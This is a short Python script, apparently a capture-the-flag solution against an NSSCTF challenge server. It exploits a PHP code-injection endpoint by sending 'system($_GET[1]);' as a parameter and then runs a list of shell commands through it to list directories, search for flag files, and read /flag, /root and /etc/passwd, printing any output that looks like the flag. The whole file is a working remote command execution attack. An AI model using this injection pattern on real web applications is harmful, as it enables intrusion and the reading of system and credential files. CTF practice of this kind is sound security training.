import requests
import re

url = "http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php"

# 更多探测命令
commands = [
    'ls -la /',  # 根目录
    'ls -la /var/www',  # 上级目录
    'ls -la /var/www/html/..',  # 父目录
    'find / -name "flag*" 2>/dev/null',  # 全局搜索 flag 文件
    'find / -name "*flag*" 2>/dev/null | head -20',
    'cat /flag',  # 根目录下的 flag
    'cat /flag.txt',
    'cat /var/www/flag',
    'ls -la /root',  # root 目录
    'cat /etc/passwd | grep flag',  # 检查 passwd
]

for cmd in commands:
    print(f"[*] 执行: {cmd}")
    r = requests.get(url, params={
        'get': 'system($_GET[1]);',
        '1': cmd
    })
    
    if '</code>' in r.text:
        output = r.text.split('</code>', 1)[-1]
        output = re.sub(r'<[^>]+>', '', output)
        output = output.strip()
        if output:
            print(f"输出:\n{output[:1000]}")
            if 'flag' in output.lower() or '{' in output or 'NSS' in output:
                print("\n>>> 可能找到 flag! <<<\n")
        else:
            print("  无输出")
    print("-"*50)